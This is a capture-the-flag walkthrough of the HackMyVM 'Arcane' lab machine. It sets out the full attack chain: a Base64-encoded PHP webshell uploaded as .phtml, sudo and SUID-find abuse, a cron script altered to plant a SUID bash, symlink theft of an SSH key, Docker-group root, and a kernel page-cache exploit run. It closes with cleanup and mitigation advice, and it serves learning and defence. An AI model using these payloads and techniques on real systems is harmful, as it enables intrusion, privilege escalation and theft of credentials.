---
layout: page
title: "Arcane - HackMyVM Writeup"
subtitle: "Complete walkthrough detailing an anonymous FTP decoy, a leetspeak web puzzle ending at an upload form, a .phtml extension-filter bypass, a Base58 sudo secret, SUID find, group-writable cron, symlink-following sudo cat, Docker group root and a Dirty Frag RxRPC page-cache root path on Ubuntu 24.04 Linux"
permalink: /ctf/writeups/hackmyvm/arcane/
platform: hackmyvm
machine_name: "Arcane"
difficulty: Medium
os: Linux
---

## 🔍 Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Arcane" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Arcane</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge medium">MEDIUM</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Medium</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## 🗺 Attack Path Overview

```mermaid
graph TD
    A["Recon: FTP :21 (vsftpd 3.0.5, anonymous) - SSH :22 (OpenSSH 9.6p1) - HTTP :80 (Apache 2.4.58, title Arcane)"] --> B["FTP holds only b00m.txt and .b00m2.txt decoys; web root links to /c0m3-@nd-p1@y/ and a second image"]
    B --> C["Gobuster with a leetspeak wordlist finds /up10@d.php and /up10@ds/"]
    C --> D["Upload filter blocks only .php: upload x.phtml with a 30-byte webshell -> uid=33(www-data)"]
    D --> E["www-data may run /usr/bin/base58 as silco: encode the 600-mode speech -> 343-char blob -> decode -> silco:@nyth!ng"]
    E --> F["SSH as silco; /usr/bin/find is SUID vi:users -> find -exec /bin/sh -p -> euid=1003(vi)"]
    F --> G["vi is in caitvi and writes /opt/p@tr01.sh, run every minute as caitlyn; append SUID-bash lines -> /tmp/.caitbash -> caitlyn -> user flag"]
    G --> H["caitlyn runs sudo -u jinx /bin/cat /var/ftp/b00m.txt; /var/ftp is root:users 0775 -> symlink to /home/jinx/.ssh/id_rsa -> cron probe captures key"]
    H --> I["SSH as jinx: member of docker -> busybox container bind-mounts / as /host -> chroot /host -> uid=0(root) -> root flag"]
    D --> J["Vector B: upload df.phar through the same form, stage /tmp/df_exp -> Dirty Frag RxRPC page-cache corruption of /etc/passwd -> uid=0(root) -> same root flag"]
    I --> K["Cleanup: restore /opt/p@tr01.sh and /var/ftp/b00m.txt, remove uploads/keys/Suid shell/Docker image, drop caches, verify su and dpkg"]
    J --> K
```

> [!NOTE]
> This writeup details the complete attack path for the **Arcane** machine on the **HackMyVM** platform. The chain is deliberately staged: every step depends on a credential or shell from the previous one, two stages wait for a one-minute cron cycle, and root is reachable through two independent vectors (Docker group membership and the Dirty Frag page-cache proof of concept). No screenshots were captured during the engagement; the evidence is the text output summarized here, with raw scan and loot captures kept in the archive's `nmap/` and `loot/` directories.

---

## 🛰 Phase 1: Reconnaissance & Enumeration

### 1. Host Discovery & Port Scanning

```bash
nmap -sT -Pn -n -p- --max-rate 2500 -T4 --max-retries 1 -oN full_tcp.txt 192.168.100.46
nmap -sT -sV -sC -Pn -n -p21,22,80 -oN services_detailed.txt 192.168.100.46
nmap -sU --top-ports 100 -T4 -n -oN udp_top100.txt 192.168.100.46
```

The full TCP sweep ran from `19:26:41` to `19:27:08` local time (26.28 s, 65,532 ports closed). The detailed scan finished in 7.57 s and the UDP scan in 33.91 s (no open UDP ports; 61 `open|filtered`, 39 `closed`).

#### Open Ports:
- **Port 21/tcp**: FTP - `vsftpd 3.0.5`, anonymous login allowed
- **Port 22/tcp**: SSH - `OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)`
- **Port 80/tcp**: HTTP - `Apache httpd 2.4.58 ((Ubuntu))`, title `Arcane`

The MAC address is `08:00:27:A1:81:E4` (Oracle VirtualBox virtual NIC), and the hostname is `arcane` running Ubuntu 24.04.3 LTS (`noble`) with kernel `6.8.0-85-generic`.

### 2. FTP on :21

Anonymous FTP is enabled with `anon_root=/var/ftp`. The listing contains one visible file and one hidden file:

```console
$ ftp 192.168.100.46
Name: anonymous
230 Login successful.
ftp> ls -la
-rw-rw-r--    1 0        100            35 Oct 15  2025 b00m.txt
-rw-rw-r--    1 0        100            18 Oct 15  2025 .b00m2.txt
```

`b00m.txt` contains `S0rry, th3r3 !s n0th!ng !n h3r3 :(` and `.b00m2.txt` contains `R3@lly n0th!ng :P`. Both are decoys. `b00m.txt` becomes important later because `caitlyn` may `sudo cat` it as `jinx`.

### 3. HTTP on :80

The root page is a 769-byte static page titled `Arcane`:

```html
<h1>W@nn@ j0!n m3?</h1>
<img src="p3w.jpg">
<h1>c0m3-@nd-p1@y</h1>
```

`p3w.jpg` is 90,633 bytes. The linked directory `/c0m3-@nd-p1@y/` returns 200 with a 784-byte page (`Last-Modified: Tue, 14 Oct 2025 15:03:16 GMT`) containing `G00d j0b!`, a second image `p3wp3w.jpg` (81,187 bytes, `Last-Modified: Tue, 14 Oct 2025 17:47:35 GMT`), and the text `But y0u h@v3 t0 g0 d33p3r!`.

Content discovery with Gobuster found no hidden application at the root, but the leet wordlist surfaced the real path:

```bash
gobuster dir -u http://192.168.100.46/ -w leet.txt -x php,html,txt
# /.htp@sswd  403
# /.ht@       403
# /.ht@cc3ss  403
# /up10@ds    301
# /up10@d.php 200
```

The 403 responses are Apache's protection for `.ht*` names; they are not interesting. `/up10@d.php` is the upload form, and `/up10@ds/` is its storage directory (initially an empty `Index of /c0m3-@nd-p1@y/up10@ds`).

Image analysis (cropping, strings, OutGuess) produced no hidden message; the two JPEGs are atmosphere, not a second puzzle.

### 4. The Upload Form

`/c0m3-@nd-p1@y/up10@d.php` is 1,431 bytes with a black/pink/mint theme, the heading `Up10@d y0ur f!13`, and a multipart form:

```html
<form action="up10@d.php" method="post" enctype="multipart/form-data">
  <input type="file" name="file" id="fileInput" required>
  <button type="submit" name="submit">Up10@d</button>
</form>
```

The filter rejects only the literal `.php` extension. `.phtml` is accepted and executed by Apache; `.phar` is accepted but stored as a file. The success banner contains `Succ3ss` and `php f!l3s @ll0w3d`.

### 5. Local Enumeration as `www-data`

The webshell runs as `uid=33(www-data) gid=33(www-data) groups=33(www-data)`. `/etc/passwd` shows the relevant accounts:

```
caitlyn:x:1000:1000::/home/caitlyn:/bin/bash
silco:x:1001:1001::/home/silco:/bin/bash
jinx:x:1002:1002::/home/jinx:/bin/bash
vi:x:1003:1003::/home/vi:/bin/bash
```

Group memberships: `users` contains `silco,jinx,vi,caitlyn`; `docker` contains `jinx`; `caitvi` contains `caitlyn,vi`. `sudo` and `adm` are empty.

The filesystem review found:

- `/etc/sudoers.d/wwwdata-base58` - `www-data ALL=(silco) NOPASSWD: /usr/bin/base58`
- `/home/silco/v3ry!mp0rt@ntsp33ch.txt` - 251 bytes, mode 600, `silco:silco`
- `/opt/p@tr01.sh` - 55 bytes, mode 0770, `caitlyn:caitvi`
- `/etc/cron.d/caitlyn_job` - `*/1 * * * * caitlyn /opt/p@tr01.sh`
- `/usr/bin/find` - SUID, mode `4750`, `vi:users`
- `/etc/sudoers.d/caitlyn_jinx_cat` - `caitlyn ALL=(jinx) NOPASSWD: /bin/cat /var/ftp/b00m.txt`
- `/var/ftp` - mode 0775, `root:users`
- `/home/jinx/p333w.txt` - 29 bytes, mode 660, `jinx:jinx`
- `/home/vi/f@th@nds.txt` - 631 bytes, mode 640, `vi:vi`

The speech file is the only file exposed by the `base58` sudo rule, and the `find` binary is the only SUID file outside the Ubuntu baseline that matters.

---

## ⚡ Phase 2: Foothold - `.phtml` Upload Bypass

The upload filter rejects only the literal `.php` extension. A 30-byte PHP webshell uploaded as `x.phtml` is accepted and executed by Apache.

`mkpayload.py` builds the 30-byte one-liner from character codes, so the literal string is not stored in the repository (many endpoint agents quarantine files containing it). Its Base64 is `PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8+`.

```bash
# 30-byte payload generated by mkpayload.py
python3 mkpayload.py

# Upload it with an accepted extension
curl -s -F 'file=@payload.php;filename=x.phtml' \
  -F 'submit=Up10@d' \
  http://192.168.100.46/c0m3-@nd-p1@y/up10@d.php

# Execute
curl -s 'http://192.168.100.46/c0m3-@nd-p1@y/up10@ds/x.phtml?cmd=id'
```

The response is:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The upload directory is `drwxr-xr-x www-data:www-data`; no traversal or rename step was needed. The webshell is the only artifact required for the first four pivots and for the Dirty Frag staging later.

---

## 🔑 Phase 3: Privilege Escalation - User

### 1. `www-data` -> `silco` via `sudo /usr/bin/base58`

`www-data` may run the Base58 CLI as `silco` without a password. The only file `silco` can read that is worth reading is the 600-mode speech. Passing the file path to the CLI makes it read the file as `silco` and print its Base58 encoding:

```console
$ sudo -u silco /usr/bin/base58 /home/silco/v3ry!mp0rt@ntsp33ch.txt
<343-character Base58 blob>
```

The blob is 343 characters (344 bytes with the trailing newline). Decoding it with the standard Bitcoin alphabet yields 251 bytes of leetspeak. The final word is `@nyth!ng`, and the credential is:

```
silco:@nyth!ng
```

The decoded speech is the author's taunt, not a flag. The value is the password for the `silco` SSH account.

### 2. `silco` -> `vi` via SUID `find`

`silco` is in `users`, and `/usr/bin/find` is `-rwsr-x--- vi users`. The SUID bit runs the binary as `vi`, and GTFOBins' `find` payload preserves that effective UID:

```console
$ find . -exec /bin/sh -p \; -quit
# id
uid=1001(silco) gid=1001(silco) euid=1003(vi) groups=1001(silco),100(users)
```

The shell is `vi` for file-access purposes. `vi` is in `caitvi`, so it can read `/opt/p@tr01.sh` and write `/home/vi`. A persistent shell is created by adding a key:

```bash
mkdir -p /home/vi/.ssh
chmod 700 /home/vi/.ssh
cat vi_key.pub >> /home/vi/.ssh/authorized_keys
chmod 600 /home/vi/.ssh/authorized_keys
```

Logging in as `vi` reads `/home/vi/f@th@nds.txt` (631 bytes) and confirms the `caitvi` group membership. The user flag is not here; it is in `caitlyn`'s home.

### 3. `vi` -> `caitlyn` via the group-writable cron script

`/opt/p@tr01.sh` is 0770 `caitlyn:caitvi`, so `vi` can edit it. The script runs every minute as `caitlyn`:

```bash
#!/bin/bash

echo "0n3 3y3 sh3r!ff !s w@tch!ng y0u!!!"
```

Two idempotent lines are appended:

```bash
cp /bin/bash /tmp/.caitbash 2>/dev/null
chmod 4755 /tmp/.caitbash 2>/dev/null
```

After the next cron cycle, `/tmp/.caitbash` is SUID root. Running it with `-p` gives `caitlyn`'s effective UID:

```console
$ /tmp/.caitbash -p -c 'id; cat /home/caitlyn/us3r.txt'
uid=1000(caitlyn) gid=1000(caitlyn) groups=1000(caitlyn),100(users),1004(caitvi)
!t's@us3rfl@gf0rh@ckmyvm
```

This is the user flag. `caitlyn` is in `users` and `caitvi`; `sudo -l` shows the rule for `/bin/cat /var/ftp/b00m.txt` as `jinx`.

### 4. `caitlyn` -> `jinx` via symlink-following `sudo cat`

`/var/ftp` is 0775 `root:users`, and `caitlyn` is in `users`, so `caitlyn` can replace the decoy `b00m.txt` with a symlink. The sudo rule invokes `/bin/cat` as `jinx`, and `cat` follows the symlink:

```bash
rm -f /var/ftp/b00m.txt
ln -s /home/jinx/.ssh/id_rsa /var/ftp/b00m.txt
sudo -n -u jinx /bin/cat /var/ftp/b00m.txt > /tmp/jinx_id_rsa
chmod 644 /tmp/jinx_id_rsa
rm -f /var/ftp/b00m.txt
```

The probe is executed by `caitlyn`'s cron job (via the same `/opt/p@tr01.sh` append), so the output is available to `vi`, which retrieves it and logs in:

```bash
ssh -i jinx_id_rsa jinx@192.168.100.46
```

`jinx`'s home contains `p333w.txt` (29 bytes) with the text `С0ngr@ts! Y0u @lm0st th3r3!` - the first character is a Cyrillic `С`, and the file is a decoy. The useful fact is the group membership:

```console
$ id
uid=1002(jinx) gid=1002(jinx) groups=1002(jinx),100(users),112(docker)
```

### 5. Decoys Evaluated and Discarded

- **FTP `b00m.txt` / `.b00m2.txt`** - taunts, no credentials.
- **`p3w.jpg` / `p3wp3w.jpg`** - no hidden payload or stego message recovered.
- **`/home/jinx/p333w.txt`** - deliberately misleading, with a homoglyph.
- **`/home/vi/f@th@nds.txt`** - lore text, not a secret.
- **`base58` package** - a real dependency, not a decoy; the sudo rule is the actual weakness.
- **`/root/r00t.txt` banner** - contains decoy lines around the real flag; the reconstructed art in `loot/root.txt` preserves them.

---

## 👑 Phase 4: Privilege Escalation - Root

### 1. Vector A - `docker` Group to `root`

`jinx` is in the `docker` group, which is equivalent to root on a default Docker installation. The target had no running containers and no images, so a small image was pulled:

```console
$ docker pull busybox
$ docker images
REPOSITORY   TAG       IMAGE ID       CREATED       SIZE
busybox      latest    850f8d5ddea5   2 weeks ago   4.27MB

$ docker run --rm -i -v /:/host busybox chroot /host /bin/sh -s
# id
uid=0(root) gid=0(root) groups=0(root)
```

The container's `/host` is the host root filesystem. `chroot /host` changes the root directory and the shell runs as host root. This is the cleanest vector and leaves only the pulled image to remove. The root flag is read from `/root/r00t.txt`, a 478-byte, 196-line joke banner whose first line is a decoy and whose line 131 is the accepted flag; the banner is reconstructed in full as `loot/root.txt` (see Flags below).

### 2. Vector B - Dirty Frag Page-Cache Corruption

The second path uses the Dirty Frag proof of concept, a Linux page-cache write primitive with two techniques:

- xfrm-ESP Page-Cache Write (`CVE-2026-43286`, fix `f4c50a4034e6`)
- RxRPC Page-Cache Write (`CVE-2026-43500`, fix `aa54b1d27fe0`)

The upstream repository is `https://github.com/v4bel/dirtyfrag` at commit `aab16fc`. It has no LICENSE file, so neither its source nor its binary is vendored in the archive. A locally built `df.phar` (66,408 bytes) was uploaded through the same form (the `.phar` extension is stored, not executed), copied to `/tmp/df_exp`, and driven through the webshell:

```bash
cp /var/www/html/c0m3-@nd-p1@y/up10@ds/df.phar /tmp/df_exp
chmod 755 /tmp/df_exp
printf '\n...\n' | timeout 60 /tmp/df_exp
```

The successful run used the RxRPC path against `/etc/passwd`, not the xfrm `/usr/bin/su` shellcode path. A trimmed extract of the captured output (the 196-line banner is abbreviated with `[...]`):

```
uid=0(root) gid=0(root) groups=0(root)
arcane
---ROOT
!t's@r00tfl@gf0rh@ckmyvm...
[... 64 lines of '|' separators omitted ...]
H@, n0, !'m m3ss!ng w!th yu0 @ga!n!
[... 64 lines of '|' separators omitted ...]
but!tr3@lly!s@r00tfl@g
[... 64 lines of '|' separators and the closing 'b00m!' line omitted ...]
```

The first line is a decoy. Line 131 contains the accepted 22-character root flag `but!tr3@lly!s@r00tfl@g`; the space after it in the banner is file formatting and is not part of the submitted token. The complete 478-byte banner is reconstructed as `loot/root.txt`.

The page-cache corruption is not persistent across a reboot, but the target was restored immediately:

```bash
echo 3 > /proc/sys/vm/drop_caches
su -c 'id'          # authentication failure again
dpkg -V passwd      # clean
```

`/usr/bin/su` and `/bin/su` both hash to `a589c7a948748a563ab65348bb99b2f48b176168e0fa8f71944c05ec96556a56`, and `/etc/passwd` contains the canonical root line.

### 3. Cleanup and Verification

The following changes were reversed:

- `/opt/p@tr01.sh` restored to the original 55 bytes, mode 0770, `caitlyn:caitvi`, mtime `2026-12-17 15:33:26`.
- `/var/ftp/b00m.txt` restored to the 35-byte decoy, mode 0664, `root:users`.
- `/home/vi/.ssh` and `/home/vi/.cache` removed.
- `/tmp/jinx_probe.sh`, `/tmp/jinx_probe.out`, `/tmp/jinx_id_rsa`, `/tmp/jinx_id_rsa.err`, `/tmp/.caitbash`, `/tmp/df_exp`, `/var/tmp/df_exp` and `/dev/shm/df_exp` removed.
- Uploaded `x.phtml`, `df.phar` and the `t_*` test files removed from `/var/www/html/c0m3-@nd-p1@y/up10@ds/`.
- Sudo timestamps under `/run/sudo/ts/` removed.
- `busybox:latest` image and all containers removed.

The post-cleanup verification (started `2026-12-17T15:49:58+00:00`) confirms the restored script and decoy, an empty `up10@ds` directory, 404 for `x.phtml` and `df.phar`, normal `/etc/passwd`, and a clean `dpkg -V passwd`. The verification was run before the final sudo-ticket removal; that last step was recorded in the local cleanup log.

---

## 🎯 Flags

**User Flag:**

```
!t's@us3rfl@gf0rh@ckmyvm
```

**Root Flag:**

```
but!tr3@lly!s@r00tfl@g
```

The user token is 24 characters, and `loot/user.flag` is 25 bytes with its trailing newline (SHA-256 `1e0c7a3a7dc8b8db7dd5ed5f071d7bd57ec838232e2a3a4c56ddd0b7e124508c`). The root token is 22 characters, and `loot/root.flag` is 23 bytes with its trailing newline (SHA-256 `410c558621d8e239a0192d69a90d73c02f88565874af34b8e16ee83383363687`).

`/root/r00t.txt` is a 478-byte, 196-line joke banner rather than a single-line flag file. Its opening line, `!t's@r00tfl@gf0rh@ckmyvm...`, is a decoy that mimics the user flag with `r00t` substituted. The accepted root flag appears on line 131 as `but!tr3@lly!s@r00tfl@g `; the banner has a trailing space after the token, but the accepted platform flag does not include it. The banner also contains the taunt `H@, n0, !'m m3ss!ng w!th yu0 @ga!n!` and ends with `b00m!`. Its exact reconstruction is `loot/root.txt` (SHA-256 `e0adcd2158dee0c814d061ea9c987619cba44142cc31e2f12f6e31998831d442`). Both the user and root flags were accepted by the HackMyVM platform.

---

## 🤖 Automated Exploitation

There is **no single end-to-end solver** for this machine. The chain is staged because each step depends on a credential or a shell from the previous step, and two steps wait for a one-minute cron cycle. The scripts under `exploits/` are parameterized reproductions of the validated commands, not a generic exploit kit.

| Script | Purpose |
|--------|---------|
| `chain1.sh` | SSH as `silco`, enumerate, read `/opt/p@tr01.sh` through SUID `find` |
| `chain2.sh` | Confirm the SUID `find` primitive with a temporary script |
| `chain3.sh` | Create a `vi` SSH key through SUID `find`; log in as `vi` |
| `chain4.sh` | Append the SUID-bash lines to `/opt/p@tr01.sh`; run as `caitlyn` |
| `chain5_test.sh` | Validate the `caitlyn` -> `jinx` sudo `cat` rule |
| `chain6.sh` | Probe `/home/jinx` candidates through the symlink trick |
| `chain7.sh` | Retrieve `jinx`'s SSH key and log in |
| `chain8.sh` | Enumerate `jinx`, including the `docker` group |
| `upload_test.sh` / `upload_test2.sh` | Map the upload extension filter |
| `mkpayload.py` | Generate the 30-byte PHP webshell from character codes |
| `decode_b58.py` | Decode the Base58 speech blob |
| `dirtyfrag_step1.sh` | Stage and drive the Dirty Frag binary |
| `dirtyfrag_restore.sh` | Drop caches and verify `su`/`passwd` |

Environment variables: `IP` (required), `PASS` for the first two scripts, `USR` (default `silco`), `KEYDIR` (default `$PWD/arcane-keys`), `W` (default `$PWD/upload_results`), `PAYLOAD_DIR` (default `/tmp/arcane_upload`), and `OUT` for the Dirty Frag output. The Dirty Frag scripts hardcode `WEB="http://$IP/c0m3-@nd-p1@y/up10@ds/x.phtml"`; change it if the webshell name differs.

Execution order:

```bash
IP=192.168.100.46 PASS='<silco-password>' ./chain1.sh
IP=192.168.100.46 PASS='<silco-password>' ./chain2.sh
IP=192.168.100.46 ./chain3.sh
IP=192.168.100.46 ./chain4.sh
IP=192.168.100.46 ./chain5_test.sh
IP=192.168.100.46 ./chain6.sh
IP=192.168.100.46 ./chain7.sh
IP=192.168.100.46 ./chain8.sh
```

After `chain8.sh`, the Docker root command is run manually from `jinx`:

```bash
docker pull busybox
docker run --rm -i -v /:/host busybox chroot /host /bin/sh -s
```

The Dirty Frag path is driven separately:

```bash
IP=192.168.100.46 ./dirtyfrag_step1.sh
IP=192.168.100.46 ./dirtyfrag_restore.sh
```

All 12 shell scripts pass `bash -n` under WSL Ubuntu 22.04, and both Python helpers pass `python3 -m py_compile`. The files are LF-only, no BOM, and the `.sh` files are executable. The generated `vi`/`jinx` keys and the upload test outputs are not committed.

The scripts mutate the target. `chain3.sh` writes `/home/vi/.ssh`; `chain4.sh` and `chain6.sh`/`chain7.sh` append to `/opt/p@tr01.sh`; `chain4.sh` creates `/tmp/.caitbash`; `chain6.sh`/`chain7.sh` create `/tmp/jinx_probe.*` and a temporary `/var/ftp/b00m.txt` symlink; `dirtyfrag_step1.sh` creates `/tmp/df_exp`. The cleanup checklist in `exploits/README.md` reverses each one.

---

## 🛡 Key Takeaways & Mitigation

1. **Extension blocklists are not upload security**: the form blocked `.php` but allowed `.phtml`, which Apache executed. Use an allowlist, randomize stored names, disable script execution in the upload directory, and store uploads outside the web root.
2. **Never grant sudo to an interpreter or encoder that can read arbitrary files**: `www-data` could run `base58` as `silco`, and passing a path made the CLI read a 600-mode secret. Pin the exact arguments, use a dedicated reader, or avoid the rule entirely.
3. **Audit SUID binaries outside the package baseline**: `/usr/bin/find` was `4750 vi:users`; `silco` only needed `users` membership to run a shell as `vi`. A SUID baseline that flags non-standard modes would have caught it.
4. **Do not let a low-privilege group write a cron-executed script**: `caitvi` could edit `/opt/p@tr01.sh`, and `caitlyn` ran it every minute. Cron scripts should be root-owned and not group-writable; hash them and alert on changes.
5. **A sudo rule that invokes `cat` on a user-writable path is a symlink oracle**: `caitlyn` replaced `/var/ftp/b00m.txt` with a link to `/home/jinx/.ssh/id_rsa`, and the sudo `cat` followed it. Resolve the real path, use a directory the invoking user cannot write, and never store private keys where another account can reach them.
6. **The `docker` group is root-equivalent**: `jinx` could mount `/` into a container and `chroot` to it. Remove users from `docker`, use rootless Docker, or expose only a restricted socket proxy.
7. **Kernel page-cache primitives are root**: Dirty Frag's RxRPC path corrupted `/etc/passwd` in the page cache and produced a root shell without a SUID binary. Keep the kernel patched, disable unused `rxrpc`/`xfrm` modules where possible, and treat public PoCs as disposable-VM-only tools.
8. **Cleanup is part of the exploit**: the cron script, FTP decoy, SUID shell, probes, uploads, Docker image and sudo timestamps all had to be reversed. Verification is what makes the writeup reproducible without leaving the box broken.

---

*Writeup by: vulnquest58 | Date: 17 December 2026*
